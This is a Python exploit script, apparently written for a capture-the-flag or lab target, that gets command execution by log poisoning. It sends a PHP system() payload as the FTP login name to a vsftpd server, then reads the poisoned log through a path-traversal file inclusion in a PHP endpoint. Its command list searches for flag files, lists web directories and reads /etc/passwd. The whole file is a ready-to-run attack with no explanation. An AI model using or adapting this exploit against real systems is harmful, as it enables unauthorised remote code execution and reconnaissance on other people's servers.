#!/usr/bin/env python3
"""
Quick command executor using the established log poisoning channel
"""

import ftplib
import requests
import time

FTP_HOST = "10.124.1.235"
FTP_PORT = 21
WEB_URL = "http://10.124.1.235/api/read.php?file=../../../../../../../var/log/vsftpd.log"

def execute_command(command):
    """Execute a command via log poisoning"""
    payload = f"<?php system('{command}'); ?>"
    
    try:
        # Poison the log
        ftp = ftplib.FTP()
        ftp.connect(FTP_HOST, FTP_PORT, timeout=10)
        try:
            ftp.login(payload, "password")
        except:
            pass
        ftp.quit()
        
        # Wait and retrieve result
        time.sleep(1)
        response = requests.get(WEB_URL, timeout=10)
        
        if response.status_code == 200:
            content = response.text
            print(f"=== Command: {command} ===")
            # Try to extract just the command output from the log
            lines = content.split('\n')
            for line in lines:
                if 'www-data' in line or ('FAIL LOGIN' in line and payload not in line):
                    # This might be our output
                    if '[' in line and '] FAIL LOGIN' in line:
                        # Extract the output between brackets
                        start = line.find('[') + 1
                        end = line.find('] FAIL LOGIN')
                        if start > 0 and end > start:
                            output = line[start:end]
                            if output.strip() and output != 'www-data':
                                print(output)
            print()
        
    except Exception as e:
        print(f"Error: {e}")

# Execute useful commands
commands = [
    "pwd",
    "ls -la",
    "find / -name '*flag*' 2>/dev/null | head -10",
    "find /var/www -name '*flag*' 2>/dev/null",
    "find /home -name '*flag*' 2>/dev/null", 
    "find /root -name '*flag*' 2>/dev/null",
    "cat /etc/passwd | grep bash",
    "ls -la /var/www/html/",
    "find /var/www/html -type f 2>/dev/null",
]

print("=== Executing Commands via Log Poisoning ===")
for cmd in commands:
    execute_command(cmd)
    time.sleep(2)  # Be nice to the server
